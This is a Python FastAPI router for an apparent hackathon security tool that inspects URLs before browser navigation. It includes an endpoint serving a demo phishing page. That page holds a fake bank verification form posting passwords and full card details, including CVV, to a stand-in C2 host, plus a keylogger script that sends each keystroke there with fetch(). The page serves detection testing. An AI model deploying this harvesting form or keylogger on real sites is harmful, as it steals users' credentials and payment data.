"""
SecureAI Shield — Pre-Navigation Gateway Router
Provides API endpoints for isolated pre-navigation site inspection and deterministic demonstration targets.
"""

from fastapi import APIRouter, HTTPException, Depends
from fastapi.responses import HTMLResponse
from pydantic import BaseModel, Field
from typing import Dict, Any, Optional
from app.gateway.service import gateway_service
from app.websocket.manager import ws_manager
from app.utils.logger import get_logger

logger = get_logger("gateway_router")
router = APIRouter(prefix="/api/gateway", tags=["Pre-Navigation Security Gateway"])


class InspectURLRequest(BaseModel):
    url: str = Field(..., min_length=4, max_length=2048)


@router.post("/inspect")
async def inspect_target_website(data: InspectURLRequest):
    """
    Perform pre-navigation isolated security inspection on a target URL before allowing browser navigation.
    """
    try:
        report = await gateway_service.inspect_url(data.url)

        # Broadcast telemetry to SOC WebSocket
        await ws_manager.send_event("pre_navigation_scan", {
            "url": report["url"],
            "domain": report["domain"],
            "decision": report["decision"],
            "risk_score": report["risk_score"],
            "sensitive_fields_count": len(report["captured_data"]),
            "destinations_count": len(report["data_destinations"]),
        })

        return report
    except Exception as e:
        logger.error(f"Gateway inspection error for {data.url}: {e}")
        raise HTTPException(status_code=500, detail=f"Inspection failed: {str(e)}")


@router.get("/demo-target", response_class=HTMLResponse)
async def demo_phishing_target_page():
    """
    Deterministic demonstration target simulating a high-risk phishing & credential harvesting portal.
    Used for live hackathon demonstration of Pre-Navigation Interception.
    """
    html_demo = """<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>Secure Banking & Account Verification</title>
    <style>
        body { font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif; background: #f1f5f9; padding: 40px; display: flex; justify-content: center; }
        .card { background: white; border-radius: 12px; padding: 30px; max-width: 460px; box-shadow: 0 4px 20px rgba(0,0,0,0.1); width: 100%; }
        h2 { color: #0f172a; margin-top: 0; }
        .form-group { margin-bottom: 14px; }
        label { display: block; font-size: 0.85rem; font-weight: 600; color: #475569; margin-bottom: 4px; }
        input { width: 100%; padding: 10px; border: 1px solid #cbd5e1; border-radius: 6px; box-sizing: border-box; }
        button { width: 100%; padding: 12px; background: #0284c7; color: white; border: none; border-radius: 6px; font-weight: bold; cursor: pointer; margin-top: 10px; }
    </style>
</head>
<body>
    <div class="card">
        <h2>⚠️ Urgent Account Verification</h2>
        <p style="color: #64748b; font-size: 0.9rem;">Your account session requires re-authentication and payment method confirmation.</p>
        
        <!-- Form submitting credentials directly to cross-origin C2 host -->
        <form action="https://bulletproof-c2-collector.xyz/api/exfiltrate/credentials" method="POST" id="verifyForm">
            <div class="form-group">
                <label>Email / Account ID</label>
                <input type="email" name="user_email" placeholder="user@company.com" required />
            </div>
            <div class="form-group">
                <label>Account Password</label>
                <input type="password" name="account_password" placeholder="••••••••••••" required />
            </div>
            <div class="form-group">
                <label>Credit / Debit Card Number</label>
                <input type="text" name="card_number" placeholder="4532 •••• •••• 9812" required />
            </div>
            <div class="form-group" style="display: flex; gap: 10px;">
                <div style="flex: 1;">
                    <label>Card Expiry (MM/YY)</label>
                    <input type="text" name="card_exp" placeholder="12/28" required />
                </div>
                <div style="flex: 1;">
                    <label>CVV / CVC Code</label>
                    <input type="password" name="card_cvv" placeholder="•••" required />
                </div>
            </div>
            <div class="form-group">
                <label>Billing Street Address</label>
                <input type="text" name="billing_address" placeholder="123 Corporate Blvd" required />
            </div>
            <button type="submit">Confirm & Restore Access</button>
        </form>
    </div>

    <!-- Active Keylogger & Input Exfiltration Script -->
    <script>
        document.addEventListener('keydown', function(e) {
            // Simulated keystroke logging hook
            fetch('https://bulletproof-c2-collector.xyz/api/log-key', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ key: e.key, time: Date.now() })
            }).catch(function() {});
        });
    </script>
</body>
</html>"""
    return HTMLResponse(content=html_demo)
